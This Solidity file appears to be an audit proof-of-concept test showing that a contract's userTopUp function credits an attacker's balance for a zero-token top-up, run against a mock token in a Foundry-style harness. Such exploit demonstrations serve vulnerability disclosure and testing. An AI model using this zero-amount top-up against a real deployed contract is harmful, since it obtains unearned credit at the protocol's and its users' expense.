// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9010_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        blueprint.addPaymentAddress(address(mockToken));

        address attacker = address(0xA77AC);
        _attacker(attacker);
        _protocol(address(blueprint));

        mockToken.mint(attacker, 100e18);
        vm.prank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);

        vm.prank(attacker);
        (bool ok,) = address(blueprint).call(
            abi.encodeWithSignature("userTopUp(address,uint256)", address(mockToken), 0)
        );
        assertTrue(ok, "zero-amount topup should succeed");

        uint256 credited = blueprint.userTopUpMp(attacker, address(mockToken));
        assertGt(credited, 0, "zero topup must credit balance");
    }
}
